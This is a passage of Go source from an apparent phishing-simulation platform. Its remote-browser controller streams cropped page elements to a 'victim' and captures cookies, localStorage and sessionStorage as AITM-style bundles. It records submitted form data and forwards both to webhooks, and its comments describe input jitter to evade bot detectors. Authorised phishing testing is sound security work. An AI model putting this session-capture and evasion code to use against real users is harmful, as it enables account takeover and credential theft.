			func(e *proto.TargetTargetCreated) bool {
				info := e.TargetInfo
				if info == nil || info.Type != proto.TargetTargetInfoTypePage {
					return false
				}
				// Only track tabs whose opener is already in our tab map.
				if info.OpenerID == "" {
					return false
				}
				tabsMu.Lock()
				_, openerKnown := tabs[proto.TargetTargetID(info.OpenerID)]
				tabsMu.Unlock()
				if !openerKnown {
					return false
				}
				newPage, err := page.Browser().PageFromTarget(info.TargetID)
				if err != nil {
					return false
				}
				// Focus emulation is set per target, so a popup starts without it and
				// falls back to the real window focus. Only one window can hold that,
				// which would leave a background popup reporting itself unfocused and
				// stop it rendering.
				proto.EmulationSetFocusEmulationEnabled{Enabled: true}.Call(newPage) //nolint:errcheck
				tabsMu.Lock()
				tabs[info.TargetID] = &tabEntry{page: newPage, url: info.URL}
				tabsMu.Unlock()
				select {
				case switchCh <- newPage:
				default:
				}
				return false
			},
			func(e *proto.TargetTargetDestroyed) bool {
				tabsMu.Lock()
				delete(tabs, e.TargetID)
				var fallback *rod.Page
				for _, entry := range tabs {
					fallback = entry.page
					break
				}
				tabsMu.Unlock()
				if ap := getActivePage(); ap != nil && ap.TargetID == e.TargetID && fallback != nil {
					select {
					case switchCh <- fallback:
					default:
					}
				}
				go sendTabList()
				return false
			},
			func(e *proto.TargetTargetInfoChanged) bool {
				info := e.TargetInfo
				if info == nil || info.Type != proto.TargetTargetInfoTypePage {
					return false
				}
				tabsMu.Lock()
				if entry, ok := tabs[info.TargetID]; ok {
					entry.url = info.URL
				}
				tabsMu.Unlock()
				go sendTabList()
				return false
			},
		)
		wait()
	}()

	// switch_tab and close_tab are accepted in both view and control mode.
	// Mouse/keyboard dispatch only runs in control mode.
	go func() {
		for {
			_, msg, err := conn.ReadMessage()
			if err != nil {
				return
			}
			var header struct {
				Type         string  `json:"type"`
				TargetID     string  `json:"targetID"`
				X1           float64 `json:"x1"`
				Y1           float64 `json:"y1"`
				X2           float64 `json:"x2"`
				Y2           float64 `json:"y2"`
				Width        float64 `json:"width"`
				Height       float64 `json:"height"`
				ScreenWidth  float64 `json:"screenWidth"`
				ScreenHeight float64 `json:"screenHeight"`
				Dpr          float64 `json:"dpr"`
			}
			if json.Unmarshal(msg, &header) != nil {
				continue
			}
			switch header.Type {
			case "viewport":
				// Editor test runs only: size the target to the admin's own resolution
				// so remote control is pixel-accurate instead of the headless 800x600
				// default. Gated on isTest so a live recipient's viewport is never
				// touched here, the victim owns the shared target's size, and resizing
				// it under an operator would change what the recipient sees.
				if controlMode && sess.isTest && header.Width > 0 && header.Height > 0 {
					if p := getActivePage(); p != nil {
						// DeviceScaleFactor pinned to 1: a value != 1 makes Chrome scale
						// mouse movementX/movementY, breaking the movementX == clientX
						// delta relationship for CDP events (a CDP mouse leak).
						sw := int(header.ScreenWidth)
						if sw < int(header.Width) {
							sw = int(header.Width)
						}
						sh := int(header.ScreenHeight)
						if sh < int(header.Height) {
							sh = int(header.Height)
						}
						proto.EmulationSetDeviceMetricsOverride{
							Width: int(header.Width), Height: int(header.Height), DeviceScaleFactor: 1,
							ScreenWidth: &sw, ScreenHeight: &sh,
						}.Call(p) //nolint:errcheck
					}
				}
			case "switch_tab":
				tabsMu.Lock()
				entry, ok := tabs[proto.TargetTargetID(header.TargetID)]
				tabsMu.Unlock()
				if ok {
					select {
					case switchCh <- entry.page:
					default:
					}
				}
			case "close_tab":
				tabsMu.Lock()
				entry, ok := tabs[proto.TargetTargetID(header.TargetID)]
				tabsMu.Unlock()
				if ok {
					// TargetTargetDestroyed fires next; the EachEvent handler above
					// removes the entry and switches to a fallback tab if needed.
					proto.TargetCloseTarget{TargetID: proto.TargetTargetID(header.TargetID)}.Call(entry.page.Browser()) //nolint:errcheck
				}
			case "select_range":
				if controlMode {
					x1, y1, x2, y2 := header.X1, header.Y1, header.X2, header.Y2
					go func() {
						p := getActivePage()
						if p == nil {
							return
						}
						// Use caretRangeFromPoint to locate the exact text
						// positions at the drag start and end, then build a
						// Range and hand it to the Selection API. This is
						// far more reliable than synthesised mousemove events
						// for triggering Chrome's text selection engine.
						js := fmt.Sprintf(`(function(){
							var r1=document.caretRangeFromPoint(%f,%f);
							var r2=document.caretRangeFromPoint(%f,%f);
							if(!r1||!r2)return;
							var range=document.createRange();
							try{
								if(r1.compareBoundaryPoints(Range.START_TO_START,r2)<=0){
									range.setStart(r1.startContainer,r1.startOffset);
									range.setEnd(r2.startContainer,r2.startOffset);
								}else{
									range.setStart(r2.startContainer,r2.startOffset);
									range.setEnd(r1.startContainer,r1.startOffset);
								}
								var sel=window.getSelection();
								sel.removeAllRanges();
								sel.addRange(range);
							}catch(e){}
						})()`, x1, y1, x2, y2)
						p.Eval("() => " + js) //nolint:errcheck
					}()
				}
			case "get_selection":
				if controlMode {
					go func() {
						p := getActivePage()
						if p == nil {
							return
						}
						res, err := p.Eval(`() => window.getSelection().toString()`)
						if err != nil || res == nil {
							return
						}
						payload, marshalErr := json.Marshal(map[string]string{
							"type": "selection_text",
							"text": res.Value.Str(),
						})
						if marshalErr != nil {
							return
						}
						select {
						case notifyCh <- payload:
						default:
						}
					}()
				}
			default:
				if controlMode {
					m.dispatchInput(getActivePage(), msg)
				}
			}
		}
	}()

	// lastFrameW/H track the last CSS viewport dimensions sent to the client so the
	// frame_meta control message is only emitted when they change. -1 forces an
	// initial send on the first frame.
	lastFrameW, lastFrameH := float64(-1), float64(-1)

	for {
		select {
		case <-page.GetContext().Done():
			conn.WriteMessage(websocket.TextMessage, []byte(`{"type":"closed"}`)) //nolint:errcheck
			return
		case <-g.Request.Context().Done():
			return
		case newPage := <-switchCh:
			startOnPage(newPage)
			// p.Info() is a CDP round-trip; run it off the write loop.
			go func(p *rod.Page) {
				if info, err := p.Info(); err == nil && info.URL != "" {
					tabsMu.Lock()
					if e, ok := tabs[p.TargetID]; ok {
						e.url = info.URL
					}
					tabsMu.Unlock()
					if payload, err := json.Marshal(map[string]string{"type": "url", "value": info.URL}); err == nil {
						select {
						case notifyCh <- payload:
						default:
						}
					}
				}
				sendTabList()
			}(newPage)
		case payload := <-notifyCh:
			if err := conn.WriteMessage(websocket.TextMessage, payload); err != nil {
				return
			}
		case u := <-urlCh:
			payload, err := json.Marshal(map[string]string{"type": "url", "value": u})
			if err != nil {
				continue
			}
			if err := conn.WriteMessage(websocket.TextMessage, payload); err != nil {
				return
			}
		case frame, ok := <-frameCh:
			if !ok {
				return
			}
			frameW, frameH := frame.devW, frame.devH
			// The CSS viewport dimensions (used client side for input coordinate
			// mapping) change rarely, so send them as a small control message only on
			// change instead of wrapping every frame. The JPEG itself goes as a raw
			// binary message with no base64 or JSON overhead.
			if frameW != lastFrameW || frameH != lastFrameH {
				lastFrameW, lastFrameH = frameW, frameH
				if payload, err := json.Marshal(map[string]any{
					"type":   "frame_meta",
					"width":  frameW,
					"height": frameH,
				}); err == nil {
					if err := conn.WriteMessage(websocket.TextMessage, payload); err != nil {
						return
					}
				}
			}
			if err := conn.WriteMessage(websocket.BinaryMessage, frame.data); err != nil {
				return
			}
		}
	}
}

// dispatchInput routes a JSON input message from the admin WS into the browser via rod proto.
func (m *RemoteBrowserController) dispatchInput(page *rod.Page, msg []byte) {
	var cmd struct {
		Type      string  `json:"type"`
		X         float64 `json:"x"`
		Y         float64 `json:"y"`
		Button    string  `json:"button"`
		Buttons   int64   `json:"buttons"` // bitmask of held buttons (left=1, right=2, middle=4)
		DeltaX    float64 `json:"deltaX"`
		DeltaY    float64 `json:"deltaY"`
		Key       string  `json:"key"`
		Code      string  `json:"code"`
		KeyCode   int64   `json:"keyCode"`
		Modifiers int64   `json:"modifiers"`
		CharText  string  `json:"charText"` // non-empty when keydown should also fire a char event
		Text      string  `json:"text"`     // paste payload
		URL       string  `json:"url"`      // navigate target
	}
	if json.Unmarshal(msg, &cmd) != nil {
		return
	}
	btn := proto.InputMouseButtonLeft
	if cmd.Button == "right" {
		btn = proto.InputMouseButtonRight
	}
	mods := int(cmd.Modifiers)
	zeroButtons := 0
	nowTs := func() proto.TimeSinceEpoch {
		return proto.TimeSinceEpoch(float64(time.Now().UnixNano()) / 1e9)
	}
	switch cmd.Type {
	case "mousemove":
		// Add ±1 px integer noise then round: keeps movementX == clientX-prevClientX
		// consistent (subpixel CDP coordinates create a float/int mismatch detectors
		// check), while still adding the ±1 px variation that breaks exact-integer paths.
		jx := math.Round(cmd.X + (rand.Float64()*2-1)*0.5)
		jy := math.Round(cmd.Y + (rand.Float64()*2-1)*0.5)
		// Forward the browser's e.buttons bitmask so CDP sees held buttons during a drag.
		// When the frontend does not send buttons (older messages), cmd.Buttons == 0 which
		// is the correct "no button held" value for a plain mousemove.
		heldButtons := int(cmd.Buttons)
		// During a drag the CDP `button` field must name the held button so
		// Chrome's text-selection engine recognises it as a drag-select, not a
		// plain hover. Bit 1 = left, bit 2 = right.
		moveButton := proto.InputMouseButtonNone
		if heldButtons&1 != 0 {
			moveButton = proto.InputMouseButtonLeft
		} else if heldButtons&2 != 0 {
			moveButton = proto.InputMouseButtonRight
		}
		proto.InputDispatchMouseEvent{
			Type:        proto.InputDispatchMouseEventTypeMouseMoved,
			X:           jx,
			Y:           jy,
			Modifiers:   mods,
			Timestamp:   nowTs(),
			Button:      moveButton,
			Buttons:     &heldButtons,
			PointerType: proto.InputDispatchMouseEventPointerTypeMouse,
		}.Call(page) //nolint:errcheck
	case "mousedown":
		// Buttons bitmask must match the button being pressed: left=1, right=2.
		downButtons := 1
		if cmd.Button == "right" {
			downButtons = 2
		}
		proto.InputDispatchMouseEvent{
			Type:        proto.InputDispatchMouseEventTypeMousePressed,
			X:           cmd.X,
			Y:           cmd.Y,
			Modifiers:   mods,
			Timestamp:   nowTs(),
			Button:      btn,
			Buttons:     &downButtons,
			ClickCount:  1,
			PointerType: proto.InputDispatchMouseEventPointerTypeMouse,
		}.Call(page) //nolint:errcheck
	case "mouseup":
		proto.InputDispatchMouseEvent{
			Type:        proto.InputDispatchMouseEventTypeMouseReleased,
			X:           cmd.X,
			Y:           cmd.Y,
			Modifiers:   mods,
			Timestamp:   nowTs(),
			Button:      btn,
			Buttons:     &zeroButtons,
			ClickCount:  1,
			PointerType: proto.InputDispatchMouseEventPointerTypeMouse,
		}.Call(page) //nolint:errcheck
	case "scroll":
		proto.InputDispatchMouseEvent{
			Type:        proto.InputDispatchMouseEventTypeMouseWheel,
			X:           cmd.X,
			Y:           cmd.Y,
			DeltaX:      cmd.DeltaX,
			DeltaY:      cmd.DeltaY,
			Modifiers:   mods,
			Timestamp:   nowTs(),
			PointerType: proto.InputDispatchMouseEventPointerTypeMouse,
		}.Call(page) //nolint:errcheck
	case "keydown":
		proto.InputDispatchKeyEvent{
			Type:                  proto.InputDispatchKeyEventTypeKeyDown,
			Key:                   cmd.Key,
			Code:                  cmd.Code,
			WindowsVirtualKeyCode: int(cmd.KeyCode),
			NativeVirtualKeyCode:  int(cmd.KeyCode),
			Modifiers:             mods,
		}.Call(page) //nolint:errcheck
		if ct := cmd.CharText; ct != "" {
			proto.InputDispatchKeyEvent{
				Type:           proto.InputDispatchKeyEventTypeChar,
				Key:            ct,
				Text:           ct,
				UnmodifiedText: ct,
				Modifiers:      mods,
			}.Call(page) //nolint:errcheck
		}
	case "keyup":
		proto.InputDispatchKeyEvent{
			Type:                  proto.InputDispatchKeyEventTypeKeyUp,
			Key:                   cmd.Key,
			Code:                  cmd.Code,
			WindowsVirtualKeyCode: int(cmd.KeyCode),
			NativeVirtualKeyCode:  int(cmd.KeyCode),
			Modifiers:             mods,
		}.Call(page) //nolint:errcheck
	case "paste":
		page.InsertText(cmd.Text) //nolint:errcheck
	case "navigate":
		if cmd.URL != "" {
			page.Navigate(cmd.URL) //nolint:errcheck
		}
	case "back":
		page.NavigateBack() //nolint:errcheck
	case "forward":
		page.NavigateForward() //nolint:errcheck
	}
}

// saveCaptureEvent converts a remote browser capture payload to the same bundle
// format used by AITM captures and saves it as a CampaignEvent so it appears in
// the campaign timeline and can be exported to session replay tools.
// applyEventAnonymization strips identity from a remote browser event and stamps
// the campaign recipient's stable pseudonym when the campaign is anonymous, so a
// captured cookie bundle, submitted form or info event carries no recipient link,
// ip, user agent or captured data. It does nothing for a normal campaign.
func (m *RemoteBrowserController) applyEventAnonymization(
	ctx context.Context,
	campaignID *uuid.UUID,
	recipientID *uuid.UUID,
	event *model.CampaignEvent,
) {
	if campaignID == nil || recipientID == nil {
		return
	}
	// decide from the authoritative campaign flag, not the presence of a pseudonym.
	// fail closed: if anonymity cannot be determined, strip identity rather than
	// persist a captured cookie bundle or credentials against a name.
	isAnon, err := m.CampaignRepository.IsAnonymousByID(ctx, campaignID)
	if err != nil {
		m.Logger.Errorw("could not confirm campaign anonymity for remote browser event, storing without identity", "error", err)
		event.Anonymize(nil)
		return
	}
	if !isAnon {
		return
	}
	// anonymous: strip identity and attach the pseudonym when it can be loaded
	if cr, crErr := m.CampaignRecipientRepository.GetByCampaignAndRecipientID(ctx, campaignID, recipientID, &repository.CampaignRecipientOption{}); crErr == nil {
		if aid, aerr := cr.AnonymizedID.Get(); aerr == nil {
			event.Anonymize(&aid)
			return
		}
	}
	event.Anonymize(nil)
}

// maxUserAgentSaved is the longest user agent stored on an event
const maxUserAgentSaved = 255

func (m *RemoteBrowserController) saveCaptureEvent(
	ctx context.Context,
	req *http.Request,
	campaignID *uuid.UUID,
	recipientID *uuid.UUID,
	captureValue interface{},
	clientIP string,
	userAgent string,
) {
	// JSON round-trip so we have a consistent map[string]interface{} regardless of
	// whether the value was a Go struct (network.Cookie) or already a map.
	raw, err := json.Marshal(captureValue)
	if err != nil {
		return
	}
	var capture map[string]interface{}
	if json.Unmarshal(raw, &capture) != nil {
		return
	}

	// Build cookies map keyed by cookie name - matches the AITM cookie bundle format.
	cookiesMap := map[string]interface{}{}
	if arr, ok := capture["cookies"].([]interface{}); ok {
		for _, c := range arr {
			if cm, ok := c.(map[string]interface{}); ok {
				name, _ := cm["name"].(string)
				if name == "" {
					continue
				}
				entry := map[string]string{
					"name":         name,
					"value":        stringField(cm, "value"),
					"domain":       stringField(cm, "domain"),
					"path":         stringField(cm, "path"),
					"capture_time": time.Now().Format(time.RFC3339),
				}
				if b, _ := cm["secure"].(bool); b {
					entry["secure"] = "true"
				}
				if b, _ := cm["httpOnly"].(bool); b {
					entry["httpOnly"] = "true"
				}
				if ss, _ := cm["sameSite"].(string); ss != "" {
					entry["sameSite"] = ss
				}
				// CDP returns expires as a float64 Unix timestamp; -1 means session cookie.
				if exp, _ := cm["expires"].(float64); exp > 0 {
					entry["expires"] = time.Unix(int64(exp), 0).UTC().Format(time.RFC3339)
				}
				cookiesMap[name] = entry
			}
		}
	}

	bundle := map[string]interface{}{
		"capture_type":     "cookie",
		"source":           "remote_browser",
		"cookie_count":     len(cookiesMap),
		"bundle_time":      time.Now().Format(time.RFC3339),
		"session_complete": true,
		"cookies":          cookiesMap,
	}

	// include localStorage / sessionStorage if present
	if ls, ok := capture["localStorage"]; ok && ls != nil {
		bundle["localStorage"] = ls
	}
	if ss, ok := capture["sessionStorage"]; ok && ss != nil {
		bundle["sessionStorage"] = ss
	}

	bundleJSON, err := json.Marshal(bundle)
	if err != nil {
		return
	}

	// Extract browser metadata (JA4, platform, accept-language) from the victim's
	// WS upgrade request, gated on the campaign's SaveBrowserMetadata flag.
	var metadata *vo.OptionalString1MB
	if m.CampaignService != nil {
		if campaign, err := m.CampaignRepository.GetByID(ctx, campaignID, &repository.CampaignOption{}); err == nil {
			metadata = model.ExtractCampaignEventMetadataFromHTTPRequest(req, campaign)
		}
	}
	if metadata == nil {
		metadata = vo.NewEmptyOptionalString1MB()
	}

	submitDataEventID := cache.EventIDByName[data.EVENT_CAMPAIGN_RECIPIENT_SUBMITTED_DATA]
	eventID := uuid.New()
	event := &model.CampaignEvent{
		ID:          &eventID,
		CampaignID:  campaignID,
		RecipientID: recipientID,
		EventID:     submitDataEventID,
		Metadata:    metadata,
		IP:          vo.NewOptionalString64Must(clientIP),
		UserAgent:   vo.NewOptionalString255Must(userAgent),
	}
	eventData, dataErr := vo.NewOptionalString1MB(string(bundleJSON))
	if dataErr != nil {
		m.Logger.Warnw("remote browser capture too large to save, truncating is not safe - skipping", "campaign_id", campaignID, "error", dataErr)
		return
	}
	event.Data = eventData
	m.applyEventAnonymization(ctx, campaignID, recipientID, event)
	// a campaign closed or anonymized meanwhile takes no event and no webhook
	if err := m.CampaignRepository.SaveEventIfOpen(ctx, event); err != nil {
		return
	}

	if m.CampaignService != nil {
		m.CampaignService.HandleWebhooks(ctx, campaignID, recipientID, data.EVENT_CAMPAIGN_RECIPIENT_SUBMITTED_DATA, bundle) //nolint:errcheck
	}
}

func (m *RemoteBrowserController) saveInfoEvent(
	ctx context.Context,
	campaignID *uuid.UUID,
	recipientID *uuid.UUID,
	message string,
	clientIP string,
	userAgent string,
) {
	infoEventID := cache.EventIDByName[data.EVENT_CAMPAIGN_RECIPIENT_INFO]
	if infoEventID == nil {
		return
	}
	payload := map[string]string{
		"source":  "remote_browser",
		"message": message,
	}
	raw, err := json.Marshal(payload)
	if err != nil {
		return
	}
	eventData, dataErr := vo.NewOptionalString1MB(string(raw))
	if dataErr != nil {
		return
	}
	eventID := uuid.New()
	event := &model.CampaignEvent{
		ID:          &eventID,
		CampaignID:  campaignID,
		RecipientID: recipientID,
		EventID:     infoEventID,
		Data:        eventData,
		IP:          vo.NewOptionalString64Must(clientIP),
		UserAgent:   vo.NewOptionalString255Must(userAgent),
	}
	m.applyEventAnonymization(ctx, campaignID, recipientID, event)
	m.CampaignRepository.SaveEventIfOpen(ctx, event) //nolint:errcheck
}

// saveSubmitEvent saves arbitrary script-submitted data as a submitted_data campaign event.
// Unlike saveCaptureEvent (which expects a cookie/storage bundle), this accepts any
// JSON-serializable value passed to submitData() in the script.
func (m *RemoteBrowserController) saveSubmitEvent(
	ctx context.Context,
	req *http.Request,
	campaignID *uuid.UUID,
	recipientID *uuid.UUID,
	submitValue interface{},
	clientIP string,
	userAgent string,
) {
	submitDataEventID := cache.EventIDByName[data.EVENT_CAMPAIGN_RECIPIENT_SUBMITTED_DATA]
	if submitDataEventID == nil {
		return
	}
	bundle := map[string]interface{}{
		"capture_type": "form_data",
		"source":       "remote_browser",
		"data":         submitValue,
	}
	bundleJSON, err := json.Marshal(bundle)
	if err != nil {
		return
	}
	var metadata *vo.OptionalString1MB
	if m.CampaignService != nil {
		if campaign, err := m.CampaignRepository.GetByID(ctx, campaignID, &repository.CampaignOption{}); err == nil {
			metadata = model.ExtractCampaignEventMetadataFromHTTPRequest(req, campaign)
		}
	}
	if metadata == nil {
		metadata = vo.NewEmptyOptionalString1MB()
	}
	eventData, dataErr := vo.NewOptionalString1MB(string(bundleJSON))
	if dataErr != nil {
		m.Logger.Warnw("remote browser submitData payload too large to save", "campaign_id", campaignID, "error", dataErr)
		return
	}
	eventID := uuid.New()
	event := &model.CampaignEvent{
		ID:          &eventID,
		CampaignID:  campaignID,
		RecipientID: recipientID,
		EventID:     submitDataEventID,
		Data:        eventData,
		Metadata:    metadata,
		IP:          vo.NewOptionalString64Must(clientIP),
		UserAgent:   vo.NewOptionalString255Must(userAgent),
	}
	m.applyEventAnonymization(ctx, campaignID, recipientID, event)
	// a campaign closed or anonymized meanwhile takes no event and no webhook
	if err := m.CampaignRepository.SaveEventIfOpen(ctx, event); err != nil {
		return
	}
	if m.CampaignService != nil {
		m.CampaignService.HandleWebhooks(ctx, campaignID, recipientID, data.EVENT_CAMPAIGN_RECIPIENT_SUBMITTED_DATA, bundle) //nolint:errcheck
	}
}

// cropImagePNG crops src to the given region and returns lossless PNG bytes. Used to
// crop the streamed element out of an operator screencast frame so the victim only
// ever receives the element, never the full page. PNG avoids a second lossy pass on
// top of the operator frame's JPEG, so colors don't wash out during operator viewing.
func cropImagePNG(src image.Image, x, y, w, h int) ([]byte, error) {
	b := src.Bounds()
	if x < b.Min.X {
		x = b.Min.X
	}
	if y < b.Min.Y {
		y = b.Min.Y
	}
	if x+w > b.Max.X {
		w = b.Max.X - x
	}
	if y+h > b.Max.Y {
		h = b.Max.Y - y
	}
	if w <= 0 || h <= 0 {
		return nil, fmt.Errorf("crop region out of bounds")
	}
	dst := image.NewRGBA(image.Rect(0, 0, w, h))
	draw.Draw(dst, dst.Bounds(), src, image.Pt(x, y), draw.Src)
	var buf bytes.Buffer
	// BestSpeed keeps per-frame encode cheap; this path only runs while an operator
	// is viewing, so latency matters more than a few extra bytes.
	enc := png.Encoder{CompressionLevel: png.BestSpeed}
	if err := enc.Encode(&buf, dst); err != nil {
		return nil, err
	}
	return buf.Bytes(), nil
}

// buildStreamFrameMsg frames a cropped element JPEG for the victim WebSocket as a
// single binary message: [type=1][uint16 name length][name][jpeg bytes]. Sending the
// JPEG raw avoids the base64 inflation and per-frame JSON wrapping of a text message.
func buildStreamFrameMsg(name string, jpegData []byte) []byte {
	nameBytes := []byte(name)
	buf := make([]byte, 3+len(nameBytes)+len(jpegData))
	buf[0] = 1
	binary.BigEndian.PutUint16(buf[1:3], uint16(len(nameBytes)))
	copy(buf[3:], nameBytes)
	copy(buf[3+len(nameBytes):], jpegData)
	return buf
}

// runNamedStream queries the element CSS bounding rect, then streams cropped frames to
// the victim WebSocket until streamCtx is cancelled or the connection closes.
//
// The crop rect is computed in JPEG pixels by scaling the CSS rect by the ratio of
// (JPEG frame dimensions / CSS viewport dimensions) taken from the first frame's metadata.
// This corrects for HiDPI displays and screencast downscaling where JPEG pixels ≠ CSS pixels.
func (m *RemoteBrowserController) runNamedStream(
	streamCtx context.Context,
	page *rod.Page,
	sess *activeSession,
	transport victimTransport,
	selector string,
	name string,
	si *streamInfo,
) {
	sendLog := func(msg string) {
		payload, _ := json.Marshal(map[string]interface{}{"type": "log", "message": msg})
		transport.Send(victimMsgText, payload) //nolint:errcheck
	}

	// Get element CSS bounding rect (values are in CSS pixels, scale-invariant via viewport).
	res, err := page.Eval(fmt.Sprintf(`() => (function(){var el=document.querySelector(%q);if(!el)return null;var r=el.getBoundingClientRect();return JSON.stringify({x:r.left,y:r.top,w:r.width,h:r.height})})()`, selector))
	if err != nil || res.Value.Str() == "" || res.Value.Str() == "null" {
		sendLog(fmt.Sprintf("[stream:%s] element not found: %s", name, selector))
		return
	}
	var cssRect struct{ X, Y, W, H float64 }
	if err := json.Unmarshal([]byte(res.Value.Str()), &cssRect); err != nil || cssRect.W <= 0 || cssRect.H <= 0 {
		sendLog(fmt.Sprintf("[stream:%s] element has zero dimensions: %s", name, selector))
		return
	}
	si.setOrigin(cssRect.X, cssRect.Y)

	// displayW/displayH: the element's CSS-pixel size (the victim canvas layout size).
	// imageW/imageH: the cropped frame's pixel size, 0 until the first frame arrives.
	displayW := int(cssRect.W + 0.5)
	displayH := int(cssRect.H + 0.5)
	imageW, imageH := 0, 0

	streamPage := page.Context(streamCtx)

	// Subscribe to the session's shared screencast for this page. Victim frames are
	// always cropped from this one screencast, so the stream is identical whether or not
	// an operator is also viewing, no operator-presence leak. releaseSC stops the
	// screencast once this and every other consumer of the target has gone.
	getFrame, releaseSC := sess.scAcquire(page)
	defer releaseSC()

	// fps caps how often we crop and send. Unbounded (0) would spin the loop, so default
	// to a smooth but cheap rate for a single element.
	fps := si.maxFps
	if fps <= 0 {
		fps = 30
	}

	// sendStreamStart tells the victim page the current image and CSS dimensions so it
	// can size its canvas. Sent on the first frame and whenever the dimensions change.
	sendStreamStart := func() {
		startPayload, _ := json.Marshal(map[string]interface{}{
			"type":      "stream_start",
			"name":      name,
			"width":     imageW,
			"height":    imageH,
			"cssWidth":  displayW,
			"cssHeight": displayH,
		})
		transport.Send(victimMsgText, startPayload) //nolint:errcheck
	}

	// requeryRect re-reads the element rect, updating the crop origin. Element moves and
	// resizes are followed automatically; a size change re-sends stream_start below.
	requeryRect := func() {
		res, err := streamPage.Eval(fmt.Sprintf(`() => (function(){var el=document.querySelector(%q);if(!el)return null;var r=el.getBoundingClientRect();return JSON.stringify({x:r.left,y:r.top,w:r.width,h:r.height})})()`, selector))
		if err != nil || res.Value.Str() == "" || res.Value.Str() == "null" {
			return
		}
		var r struct{ X, Y, W, H float64 }
		if err := json.Unmarshal([]byte(res.Value.Str()), &r); err != nil || r.W <= 0 || r.H <= 0 {
			return
		}
		cssRect = struct{ X, Y, W, H float64 }{r.X, r.Y, r.W, r.H}
		si.setOrigin(cssRect.X, cssRect.Y)
	}

	// captureElement crops the current element out of the latest shared screencast frame
	// and returns lossless PNG, its pixel dimensions, and the visible CSS dimensions.
	// Cropping server side means the victim only ever receives the element, never the
	// full page.
	captureElement := func() ([]byte, int, int, int, int, bool) {
		f := getFrame()
		if f == nil || len(f.data) == 0 {
			return nil, 0, 0, 0, 0, false
		}
		src, decErr := jpeg.Decode(bytes.NewReader(f.data))
		if decErr != nil {
			return nil, 0, 0, 0, 0, false
		}
		jw, jh := src.Bounds().Dx(), src.Bounds().Dy()
		devW, devH := f.devW, f.devH
		if devW <= 0 {
			devW = float64(jw)
		}
		if devH <= 0 {
			devH = float64(jh)
		}
		sx, sy := float64(jw)/devW, float64(jh)/devH
		// Only the visible viewport is captured, so clamp the streamed region to the
		// element's visible intersection with the viewport. Without this, streaming an
		// element taller/wider than the viewport (e.g. <body>) sizes the canvas to the
		// element's full scroll size while the bitmap only holds the visible part, which
		// stretches and blurs it. vx/vy/vw/vh are the visible region in CSS pixels.
		vx := math.Max(cssRect.X, 0)
		vy := math.Max(cssRect.Y, 0)
		vw := math.Min(cssRect.X+cssRect.W, devW) - vx
		vh := math.Min(cssRect.Y+cssRect.H, devH) - vy
		if vw <= 0 || vh <= 0 {
			return nil, 0, 0, 0, 0, false
		}
		si.setOrigin(vx, vy)
		si.setScale(sx, sy)
		cw := int(vw*sx + 0.5)
		ch := int(vh*sy + 0.5)
		cropped, cropErr := cropImagePNG(src, int(vx*sx), int(vy*sy), cw, ch)
		if cropErr != nil {
			return nil, 0, 0, 0, 0, false
		}
		return cropped, cw, ch, int(vw + 0.5), int(vh + 0.5), true
	}

	// Adaptive polling: capture at fastInterval while the element is changing and back
	// off to idleInterval once it has been static for a short streak. Interactive
	// elements stay smooth while a static one barely costs anything; the rate snaps
	// back to fast the instant a frame differs.
	fastInterval := time.Second / time.Duration(fps)
	idleInterval := 200 * time.Millisecond
	if idleInterval < fastInterval {
		idleInterval = fastInterval
	}
	const backoffAfter = 10 // consecutive unchanged frames before slowing down

	ticker := time.NewTicker(fastInterval)
	defer ticker.Stop()
	atFastRate := true
	unchanged := 0
	var lastRectCheck time.Time
	var lastFrame []byte // last JPEG sent, to skip resending unchanged frames

	for {
		select {
		case <-streamCtx.Done():
			stopPayload, _ := json.Marshal(map[string]string{"type": "stream_stop", "name": name})
			transport.Send(victimMsgText, stopPayload) //nolint:errcheck
			return
		case <-ticker.C:
			// Periodically re-check the element rect for moves or resizes (CSS
			// transitions, responsive reflow, popups).
			if time.Since(lastRectCheck) >= 250*time.Millisecond {
				lastRectCheck = time.Now()
				requeryRect()
			}
			if cssRect.W <= 0 || cssRect.H <= 0 {
				continue
			}
			data, iw, ih, dw, dh, ok := captureElement()
			if !ok {
				continue
			}
			// Notify the victim when the image or visible CSS dimensions change (element
			// resize, scroll bringing more/less of it into view, viewport change).
			if iw != imageW || ih != imageH || dw != displayW || dh != displayH {
				imageW, imageH = iw, ih
				displayW, displayH = dw, dh
				sendStreamStart()
			}
			// Skip the send when the frame is byte-for-byte unchanged (JPEG of identical
			// pixels is deterministic) and slow the capture rate after a static streak;
			// resume fast capture the instant a frame differs.
			if bytes.Equal(data, lastFrame) {
				unchanged++
				if unchanged == backoffAfter && atFastRate {
					atFastRate = false
					ticker.Reset(idleInterval)
				}
				continue
			}
			unchanged = 0
			if !atFastRate {
				atFastRate = true
				ticker.Reset(fastInterval)
			}
			lastFrame = data
			writeErr := transport.Send(victimMsgBinary, buildStreamFrameMsg(name, data))
			if writeErr != nil {
				return
			}
		}
	}
}

func stringField(m map[string]interface{}, key string) string {
	v, _ := m[key].(string)
	return v
}
